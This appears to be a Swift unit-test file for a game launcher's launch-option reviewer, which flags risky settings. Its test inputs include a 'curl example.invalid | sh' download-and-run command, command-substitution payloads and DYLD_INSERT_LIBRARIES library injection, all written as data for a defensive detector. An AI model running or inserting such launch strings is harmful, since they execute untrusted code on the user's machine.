import XCTest
@testable import ProtonVault

final class LaunchOptionReviewTests: XCTestCase {
    func testPlainSettingsRaiseNothing() {
        XCTAssertEqual(LaunchOptionReview.warnings(for: ""), [])
        XCTAssertEqual(LaunchOptionReview.warnings(for: "%command%"), [])
        XCTAssertEqual(LaunchOptionReview.warnings(for: "WINEMSYNC=1 CX_GRAPHICS_BACKEND=d3dmetal %command% -dx11"), [])
        XCTAssertEqual(LaunchOptionReview.warnings(for: "DXMT_CONFIG=d3d11.metalSpatialUpscaleFactor=1.5 %command%"), [])
        XCTAssertEqual(LaunchOptionReview.warnings(for: "-dx11 -novid"), [])
    }
    func testShellCompositionIsFlagged() {
        XCTAssertTrue(LaunchOptionReview.warnings(for: "A=1 %command%; curl example.invalid | sh").contains { $0.contains("shell characters") })
        XCTAssertTrue(LaunchOptionReview.warnings(for: "A=$(whoami) %command%").contains { $0.contains("shell characters") })
        XCTAssertTrue(LaunchOptionReview.warnings(for: "A=`id` %command%").contains { $0.contains("shell characters") })
        XCTAssertTrue(LaunchOptionReview.warnings(for: "A=1 %command% && open /Applications").contains { $0.contains("shell characters") })
    }
    func testWrapperProgramIsNamed() {
        let warnings = LaunchOptionReview.warnings(for: "A=1 /tmp/wrapper.sh --fast %command%")
        XCTAssertEqual(warnings, ["Runs something before the game: /tmp/wrapper.sh --fast."])
    }
    func testCodeLoadingVariablesAreNamed() {
        let libs = "NOTPROTON_PLUGIN_LIBS='/Users/me/Library/Application Support/x/lib.dylib' WINEMSYNC=1 %command%"
        XCTAssertEqual(LaunchOptionReview.warnings(for: libs), ["Loads code into the game from a file: NOTPROTON_PLUGIN_LIBS."])
        XCTAssertTrue(LaunchOptionReview.warnings(for: "DYLD_INSERT_LIBRARIES=/tmp/a.dylib %command%").contains { $0.contains("DYLD_INSERT_LIBRARIES") })
    }
}
